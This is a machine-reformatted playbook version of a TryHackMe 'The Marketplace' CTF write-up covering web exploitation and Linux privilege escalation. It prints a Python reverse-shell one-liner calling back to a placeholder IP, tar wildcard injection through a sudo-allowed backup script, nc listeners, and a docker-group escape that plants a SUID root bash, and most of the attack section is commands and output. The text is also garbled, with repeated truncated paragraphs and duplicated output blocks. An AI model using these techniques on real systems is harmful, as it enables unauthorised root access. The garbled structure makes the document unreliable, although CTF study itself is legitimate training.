# The Marketplace

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-9CB4DEF5C2A86D74`
> Repository: siunam321/CTF-Writeups
> Original path: TryHackMe/The-Marketplace/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TryHackMe/The-Marketplace/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** TryHackMe
**Difficulty:** 

## Description

Welcome to my another writeup! In this TryHackMe The Marketplace room, there are tons of stuff that's worth learning! Without further ado, let's dive in.

## Concept

Welcome to my another writeup! In this TryHackMe The Marketplace room, there are tons of stuff that's worth learning! Without further ado, let's dive in.

## Objective

Reproduce the documented solution for The Marketplace and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- HTTP on Port 80
- HTTP on Port 80 (command 2)
- HTTP on Port 80 (command 3)
- jake to michael

## Tools

netcat, python, file, docker

## Phases

### analysis: HTTP on Port 80

Always enumerate HTTP first, as it has the largest attack vectors. In the index page, we can see there are 2 users: michael and jake. And we also see that there is a login page! Let's test SQL Injection to bypass authentication! Nope. Looks like it's not vulnerable to SQL Injection. Then why don't we register a new user? Maybe there is a vulnerablility waiting for us! Let's login into the newly created account! We can see that there are 2 things that's worth to investigate: New listing and Messa

Documented artifact:
document.write('')

### analysis: HTTP on Port 80 (command 2)

Always enumerate HTTP first, as it has the largest attack vectors. In the index page, we can see there are 2 users: michael and jake. And we also see that there is a login page! Let's test SQL Injection to bypass authentication! Nope. Looks like it's not vulnerable to SQL Injection. Then why don't we register a new user? Maybe there is a vulnerablility waiting for us! Let's login into the newly created account! We can see that there are 2 things that's worth to investigate: New listing and Messa

Documented artifact:
token=<REDACTED_SECRET>

### analysis: HTTP on Port 80 (command 3)

Always enumerate HTTP first, as it has the largest attack vectors. In the index page, we can see there are 2 users: michael and jake. And we also see that there is a login page! Let's test SQL Injection to bypass authentication! Nope. Looks like it's not vulnerable to SQL Injection. Then why don't we register a new user? Maybe there is a vulnerablility waiting for us! Let's login into the newly created account! We can see that there are 2 things that's worth to investigate: New listing and Messa

Documented artifact:
<REDACTED_FLAG>

### analysis: jake to michael

Sudo Permission: User jake is able to run /opt/backups/backup.sh as michael! Let's check that out! /opt/backups/backup.sh: The tar command is using a wildcard(*), which means we can escalate to michael!! Note: We can't exploit the relative path, as it has secure_path variable. According to GTFOBins, we can spawn a interactive shell via abusing the wildcard! 1. Create a python reverse shell: 2. Create 2 files to trigger the reverse shell: 3. Setup a nc listener and run the sudo command: And we're

Documented artifact:
jake@the-marketplace:~$ sudo -l
Matching Defaults entries for jake on the-marketplace:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User jake may run the following commands on the-marketplace:
    (michael) NOPASSWD: /opt/backups/backup.sh

**Expected:** jake@the-marketplace:~$ ls -lah /opt/backups/backup.sh 
-rwxr-xr-x 1 michael michael 73 Aug 23  2020 /opt/backups/backup.sh
...
┌──(root💀siunam)-[~/ctf/thm/ctf/The_Marketplace]
└─# nc -lnvp 443
listening on [any] 443 ...

jake@the-marketplace:/opt/backups$ sudo -u michael /opt/backups/backup.sh

┌──(root💀siunam)-[~/ctf/thm/ctf/The_Marketplace]
└─# nc -lnvp 443
listening on [any] 443 ...
connect to [{target_ip}] from (UNKNOWN) [{target_ip}] 57820
michael@the-marketplace:/opt/backups$ whoami;hostname;id;ip a
whoami;hostname;id;ip a
michael
the-marketplace
uid=1002(michael) gid=1002(michael) groups=1002(michael),999(docker)
[...]
2: eth0:  mtu 9001 qdisc fq_codel state UP group default qlen 1000
    link/ether 02:bf:a1:53:5e:5f brd ff:ff:ff:ff:ff:ff
    inet {target_ip}/16 brd {target_ip} scope global dynamic eth0
       valid_lft 2251sec preferred_lft 2251sec
    inet6 fe80::bf:a1ff:fe53:5e5f/64 scope link 
       valid_lft forever preferred_lft forever
[...]

### analysis: jake to michael (command 2)

Sudo Permission: User jake is able to run /opt/backups/backup.sh as michael! Let's check that out! /opt/backups/backup.sh: The tar command is using a wildcard(*), which means we can escalate to michael!! Note: We can't exploit the relative path, as it has secure_path variable. According to GTFOBins, we can spawn a interactive shell via abusing the wildcard! 1. Create a python reverse shell: 2. Create 2 files to trigger the reverse shell: 3. Setup a nc listener and run the sudo command: And we're

```bash
#!/bin/bash
echo "Backing up files...";
tar cf /opt/backups/backup.tar *
```

**Expected:** jake@the-marketplace:~$ ls -lah /opt/backups/backup.sh 
-rwxr-xr-x 1 michael michael 73 Aug 23  2020 /opt/backups/backup.sh
...
┌──(root💀siunam)-[~/ctf/thm/ctf/The_Marketplace]
└─# nc -lnvp 443
listening on [any] 443 ...

jake@the-marketplace:/opt/backups$ sudo -u michael /opt/backups/backup.sh

┌──(root💀siunam)-[~/ctf/thm/ctf/The_Marketplace]
└─# nc -lnvp 443
listening on [any] 443 ...
connect to [{target_ip}] from (UNKNOWN) [{target_ip}] 57820
michael@the-marketplace:/opt/backups$ whoami;hostname;id;ip a
whoami;hostname;id;ip a
michael
the-marketplace
uid=1002(michael) gid=1002(michael) groups=1002(michael),999(docker)
[...]
2: eth0:  mtu 9001 qdisc fq_codel state UP group default qlen 1000
    link/ether 02:bf:a1:53:5e:5f brd ff:ff:ff:ff:ff:ff
    inet {target_ip}/16 brd {target_ip} scope global dynamic eth0
       valid_lft 2251sec preferred_lft 2251sec
    inet6 fe80::bf:a1ff:fe53:5e5f/64 scope link 
       valid_lft forever preferred_lft forever
[...]

### analysis: jake to michael (command 3)

Sudo Permission: User jake is able to run /opt/backups/backup.sh as michael! Let's check that out! /opt/backups/backup.sh: The tar command is using a wildcard(*), which means we can escalate to michael!! Note: We can't exploit the relative path, as it has secure_path variable. According to GTFOBins, we can spawn a interactive shell via abusing the wildcard! 1. Create a python reverse shell: 2. Create 2 files to trigger the reverse shell: 3. Setup a nc listener and run the sudo command: And we're

Documented artifact:
jake@the-marketplace:/opt/backups$ cat  revshell.sh
> python3 -c 'import os,pty,socket;s=socket.socket();s.connect(("{target_ip}",443));[os.dup2(s.fileno(),f)for f in(0,1,2)];pty.spawn("/bin/bash")'
> EOF

jake@the-marketplace:/opt/backups$ chmod +x revshell.sh

**Expected:** jake@the-marketplace:~$ ls -lah /opt/backups/backup.sh 
-rwxr-xr-x 1 michael michael 73 Aug 23  2020 /opt/backups/backup.sh
...
┌──(root💀siunam)-[~/ctf/thm/ctf/The_Marketplace]
└─# nc -lnvp 443
listening on [any] 443 ...

jake@the-marketplace:/opt/backups$ sudo -u michael /opt/backups/backup.sh

┌──(root💀siunam)-[~/ctf/thm/ctf/The_Marketplace]
└─# nc -lnvp 443
listening on [any] 443 ...
connect to [{target_ip}] from (UNKNOWN) [{target_ip}] 57820
michael@the-marketplace:/opt/backups$ whoami;hostname;id;ip a
whoami;hostname;id;ip a
michael
the-marketplace
uid=1002(michael) gid=1002(michael) groups=1002(michael),999(docker)
[...]
2: eth0:  mtu 9001 qdisc fq_codel state UP group default qlen 1000
    link/ether 02:bf:a1:53:5e:5f brd ff:ff:ff:ff:ff:ff
    inet {target_ip}/16 brd {target_ip} scope global dynamic eth0
       valid_lft 2251sec preferred_lft 2251sec
    inet6 fe80::bf:a1ff:fe53:5e5f/64 scope link 
       valid_lft forever preferred_lft forever
[...]

### analysis: michael to root

In the above id's output, we can see that michael is inside the docker group, which means we can escalate to root by spawning a insecure docker container! To do so, I'll: 1. Spawn a root shell in one of those containers: We're root inside the container. 2. Copy /bin/bash to /opt/backups, and add SUID set bit to the copied bash: 3. Exit current container, and spawn a root shell via -p option in bash. This will spawn a SUID privilege bash: We're root! :D

Documented artifact:
michael@the-marketplace:/opt/backups$ docker images
REPOSITORY                   TAG                 IMAGE ID            CREATED             SIZE
themarketplace_marketplace   latest              6e3d8ac63c27        24 months ago       2.16GB
nginx                        latest              4bb46517cac3        2 years ago         133MB
node                         lts-buster          9c4cc2688584        2 years ago         886MB
mysql                        latest              0d64f46acfd1        2 years ago         544MB
alpine                       latest              a24bb4013296        2 years ago         5.57MB

**Expected:** michael@the-marketplace:/opt/backups$ docker run -v /:/mnt --rm -it alpine chroot /mnt bash
[...]
root@82c36fdf20ef:/# whoami;hostname;id;ip a
whoami;hostname;id;ip a
root
82c36fdf20ef
uid=0(root) gid=0(root) groups=0(root),1(daemon),2(bin),3(sys),4(adm),6(disk),10(uucp),11,20(dialout),26(tape),27(sudo)
[...]
11: eth0@if12:  mtu 1500 qdisc noqueue state UP group default 
    link/ether 02:42:ac:11:00:02 brd ff:ff:ff:ff:ff:ff link-netnsid 0
    inet {target_ip}/16 brd {target_ip} scope global eth0
       valid_lft forever preferred_lft forever
...
root@82c36fdf20ef:/# exit

michael@the-marketplace:/opt/backups$ /opt/backups/root_bash -p

root_bash-4.4# whoami;hostname;id;ip a
root
the-marketplace
uid=1002(michael) gid=1002(michael) euid=0(root) egid=0(root) groups=0(root),999(docker),1002(michael)
[...]
2: eth0:  mtu 9001 qdisc fq_codel state UP group default qlen 1000
    link/ether 02:bf:a1:53:5e:5f brd ff:ff:ff:ff:ff:ff
    inet {target_ip}/16 brd {target_ip} scope global dynamic eth0
       valid_lft 1807sec preferred_lft 1807sec
    inet6 fe80::bf:a1ff:fe53:5e5f/64 scope link 
       valid_lft forever prefe

### analysis: michael to root (command 2)

In the above id's output, we can see that michael is inside the docker group, which means we can escalate to root by spawning a insecure docker container! To do so, I'll: 1. Spawn a root shell in one of those containers: We're root inside the container. 2. Copy /bin/bash to /opt/backups, and add SUID set bit to the copied bash: 3. Exit current container, and spawn a root shell via -p option in bash. This will spawn a SUID privilege bash: We're root! :D

Documented artifact:
root@82c36fdf20ef:/# cp /bin/bash /opt/backups/root_bash

root@82c36fdf20ef:/# chmod +s /opt/backups/root_bash

root@82c36fdf20ef:/# ls -lah /opt/backups/root_bash
-rwsr-sr-x 1 root root 1.1M Aug 30 11:26 /opt/backups/root_bash

**Expected:** michael@the-marketplace:/opt/backups$ docker run -v /:/mnt --rm -it alpine chroot /mnt bash
[...]
root@82c36fdf20ef:/# whoami;hostname;id;ip a
whoami;hostname;id;ip a
root
82c36fdf20ef
uid=0(root) gid=0(root) groups=0(root),1(daemon),2(bin),3(sys),4(adm),6(disk),10(uucp),11,20(dialout),26(tape),27(sudo)
[...]
11: eth0@if12:  mtu 1500 qdisc noqueue state UP group default 
    link/ether 02:42:ac:11:00:02 brd ff:ff:ff:ff:ff:ff link-netnsid 0
    inet {target_ip}/16 brd {target_ip} scope global eth0
       valid_lft forever preferred_lft forever
...
root@82c36fdf20ef:/# exit

michael@the-marketplace:/opt/backups$ /opt/backups/root_bash -p

root_bash-4.4# whoami;hostname;id;ip a
root
the-marketplace
uid=1002(michael) gid=1002(michael) euid=0(root) egid=0(root) groups=0(root),999(docker),1002(michael)
[...]
2: eth0:  mtu 9001 qdisc fq_codel state UP group default qlen 1000
    link/ether 02:bf:a1:53:5e:5f brd ff:ff:ff:ff:ff:ff
    inet {target_ip}/16 brd {target_ip} scope global dynamic eth0
       valid_lft 1807sec preferred_lft 1807sec
    inet6 fe80::bf:a1ff:fe53:5e5f/64 scope link 
       valid_lft forever prefe

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `TryHackMe/The-Marketplace/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TryHackMe/The-Marketplace/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
